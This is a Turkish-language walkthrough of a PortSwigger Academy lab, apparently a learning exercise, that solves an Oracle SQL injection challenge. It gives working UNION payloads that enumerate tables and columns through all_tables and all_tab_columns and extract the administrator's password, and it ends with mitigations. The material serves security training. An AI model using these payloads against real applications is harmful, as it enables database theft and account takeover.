# SQL Injection: Veritabanı İçeriğini Listeleme (Oracle)
**Platform:** PortSwigger Web Security Academy | **Zorluk:** Practitioner

## Özet
Ürün kategorisi filtresindeki `category` parametresi üzerinden UNION attack ile Oracle veritabanının şeması keşfedildi, kullanıcı tablosu bulundu ve `administrator` kullanıcısının parolası elde edilerek giriş yapıldı.

## Zafiyet ve Tespit
Kategori filtresi isteği Burp Suite ile yakalandı (`GET /filter?category=Accessories`). Arka plandaki sorgunun şuna benzediği varsayıldı:

```sql
SELECT * FROM products WHERE category = 'Accessories' AND released = 1
```

Kolon sayısı ve text kolonları aşağıdaki payload ile doğrulandı:

```sql
'+UNION+SELECT+'abc','def'+FROM+dual--
```

Response'da `abc`/`def` değerleri görüldü, sorgunun 2 kolon döndürdüğü ve her ikisinin de text kabul ettiği doğrulandı.

## Payload

**1. Veritabanındaki tabloları listeleme:**
```sql
'+UNION+SELECT+table_name,NULL+FROM+all_tables--
```
`all_tables`, Oracle'a özgü bir sistem view'ı olup veritabanındaki tüm tabloları listeler. Dönen sonuçlar arasında kullanıcı verisini tutan tablo olarak `USERS_GHOJVR` tespit edildi.

**2. Tablonun kolonlarını listeleme:**
```sql
'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_GHOJVR'--
```
`all_tab_columns` view'ı belirtilen tablonun kolon isimlerini döndürür. Bu sorgu sonucunda `USERNAME_DHYBQV` ve `PASSWORD_OCIOIX` kolonları bulundu.

**3. Kullanıcı adı ve parolaları çekme:**
```sql
'+UNION+SELECT+USERNAME_DHYBQV,+PASSWORD_OCIOIX+FROM+USERS_GHOJVR--
```
Bu sorgu ile tablodaki tüm kullanıcı adı/parola çiftleri response'a döküldü. `administrator` kullanıcısının parolası olarak `2egehdjw9gqjdye3kyqy` elde edildi.

Elde edilen parola ile `administrator` kullanıcısı olarak giriş yapıldı ve lab çözüldü.

## Etki ve Önlem
**Etki:** Saldırgan, Oracle'ın `all_tables` ve `all_tab_columns` sistem view'ları üzerinden veritabanı şemasını tamamen keşfedebilir ve hassas tabloları (kullanıcı adı/parola tutan tablolar dahil) doğrudan okuyabilir. Bu, tüm kullanıcı hesaplarının ele geçirilmesine yol açabilir.
**Önlem:** Parametreli sorgu kullanmak, veritabanı kullanıcısına en az yetki prensibini uygulamak (sistem view'larına erişimi kısıtlamak), parolaları düz metin yerine güçlü hash algoritmalarıyla (bcrypt, argon2) saklamak.
**Araçlar:** Burp Suite (Proxy, Repeater)
